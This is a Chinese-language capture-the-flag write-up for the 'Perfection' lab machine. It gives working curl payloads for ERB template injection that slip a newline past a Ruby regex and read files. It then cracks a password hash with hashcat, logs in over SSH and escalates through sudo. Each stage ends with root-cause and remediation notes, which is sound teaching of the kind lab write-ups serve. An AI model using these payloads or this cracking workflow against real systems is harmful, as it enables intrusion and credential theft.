# Perfection — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与目标

Perfection 对外提供一个加权成绩计算网站。目标仅开放 HTTP 与 SSH；Web 应用由 Nginx 反向代理到本机 Sinatra / WEBrick 服务。计算器最多接受五组类别、成绩和权重，所有权重之和必须为 100。

本题有两个独立取旗阶段：

1. 通过计算器中的模板注入，以 Web 进程实际运行的 Susan 身份读取 User Flag。
2. 从本地邮件与 SQLite 数据库中恢复 Susan 的凭据，使用 SSH 登录，再利用 sudo 组的权限取得 Root Flag。

原题的 Sinatra 应用代码根据公开的完整源码分析重建。重点是保留实际的参数验证与 ERB 拼接方式，而不是添加额外的 Flag 接口。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第一阶段：通过 ERB 模板注入取得 User Flag

### 目标与前置条件

从公开网站开始，访问首页并打开 Weighted Grade Calculator。计算表单位于：

- GET /weighted-grade
- POST /weighted-grade-calc

表单要求五组类别、成绩和权重，权重总和必须为 100。类别名称通常只允许字母、数字、空格和斜线。

### 侦察、发现与判断

观察 HTTP 响应头和页面页脚，可以识别 Nginx、Ruby 与 WEBrick。Sinatra 常使用 ERB 作为模板引擎，因此当输入内容会被计算结果再次显示时，应考虑服务端模板注入。

直接在类别字段输入包含尖括号或 ERB 标记的内容会被拒绝。继续测试可发现验证表达式使用 Ruby 正则表达式：

~~~ruby
/^[a-zA-Z0-9\/ ]+$/
~~~

Ruby 的 ^ 和 $ 是行锚点，不是整个字符串的绝对起止锚点。正则表达式会在换行处重新匹配，因此输入中只要第一行符合白名单，后续行仍可能携带未经验证的模板内容。

### 利用过程与 Flag 验证

先用简单表达式确认 ERB 执行，再读取当前应用进程可访问的文件。下面的请求保留正常的五组表单数据，并将换行与 ERB 表达式放进第一个类别：

~~~bash
curl -sS http://TARGET/weighted-grade-calc \
  --data-urlencode $'category1=0xdf\n<%= 7 * 7 %>' \
  -d 'grade1=80&weight1=25' \
  -d 'category2=Literature&grade2=100&weight2=55' \
  -d 'category3=Physics&grade3=93&weight3=20' \
  -d 'category4=N%2FA&grade4=0&weight4=0' \
  -d 'category5=N%2FA&grade5=0&weight5=0'
~~~

当响应中出现计算结果 49，说明用户输入进入了 ERB 求值过程。将表达式替换为文件读取：

~~~bash
curl -sS http://TARGET/weighted-grade-calc \
  --data-urlencode $'category1=0xdf\n<%= File.read("/home/susan/user.txt") %>' \
  -d 'grade1=80&weight1=25' \
  -d 'category2=Literature&grade2=100&weight2=55' \
  -d 'category3=Physics&grade3=93&weight3=20' \
  -d 'category4=N%2FA&grade4=0&weight4=0' \
  -d 'category5=N%2FA&grade5=0&weight5=0'
~~~

响应会包含 User Flag。此时执行身份是 susan，而不是独立的 www-data 服务账户；这是本题真实的应用进程权限边界。

### 原理与漏洞根因

问题不在 ERB 本身，而在于应用把用户可控的类别字符串直接拼接进新的 ERB 模板，然后调用 result(binding) 执行：

1. 外层表单参数先经过正则表达式检查。
2. 类别字符串被拼入模板源码，而不是作为普通模板数据传入。
3. ERB 对拼接后的模板进行解析，并在当前 Ruby binding 中执行表达式。
4. Ruby 正则的行锚点允许换行后的第二行避开预期的整串白名单验证。

正确做法是先在 Ruby 代码中完成数值计算，再把类别名称作为普通数据传给固定模板。不要将不可信输入拼接为模板源码；如确实需要验证整串内容，应使用能够匹配整个字符串的锚点并拒绝换行。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第二阶段：恢复 Susan 的凭据并取得 Root Flag

### 目标与前置条件

本阶段以前一阶段已经验证的 Susan 应用进程执行能力为前提。目标是取得 Susan 的 SSH 登录凭据，再检查她的本地权限。

### 侦察、发现与判断

先读取邮件：

~~~bash
cat /var/mail/susan
~~~

邮件说明密码采用如下结构：

~~~text
{firstname}_{firstname backwards}_{random integer from 1 to 1,000,000,000}
~~~

对于 Susan，前缀为 susan_nasus_。随后检查迁移目录中的 SQLite 数据库：

~~~bash
sqlite3 /home/susan/Migration/pupilpath_credentials.db \
  "SELECT name, password FROM users;"
~~~

Susan 的记录包含一个 64 位十六进制摘要。结合记录格式与密码策略，可将其作为原始 SHA-256 摘要处理。

### 利用过程与 Flag 验证

将 Susan 的摘要保存到本地文件，使用 Hashcat 的 SHA-256 模式与增量数字掩码：

~~~bash
hashcat -m 1400 -a 3 --increment --increment-min 13 --increment-max 21 \
  susan.hash 'susan_nasus_?d?d?d?d?d?d?d?d?d'
~~~

-m 1400 表示 Raw SHA-256，-a 3 表示掩码攻击，?d 表示一个十进制数字；--increment 让 Hashcat 从较短的数字长度逐步尝试到掩码上限。

使用恢复出的密码登录：

~~~bash
ssh susan@TARGET
~~~

登录后确认本地用户权限：

~~~bash
id
sudo -l
~~~

Susan 属于 sudo 组，系统默认 sudoers 规则允许该组成员通过密码验证后以任意用户身份运行命令。取得 Root Flag：

~~~bash
sudo -i
cat /root/root.txt
~~~

### 原理与漏洞根因

这里是多个配置问题的组合：

- 邮件暴露了账户密码的生成规则，显著缩小了候选空间。
- 数据库保存可快速计算的无盐 SHA-256 摘要，不适合存储用户密码。
- 恢复出的应用账户密码同时用于 SSH，形成凭据复用。
- Susan 被授予完整 sudo 组权限，因此一旦取得她的密码，就能执行任意 Root 命令。

生产环境应使用 Argon2id、scrypt 或合适参数的 bcrypt 等专用密码哈希算法，为每条记录使用独立随机盐；密码策略不能采用可预测的个人信息组合；不同服务应使用不同凭据；sudo 应按任务授予最小权限，而不是给普通业务账户完整管理员权限。
<!-- TTP-WRITEUP:STAGE:END root-flag -->
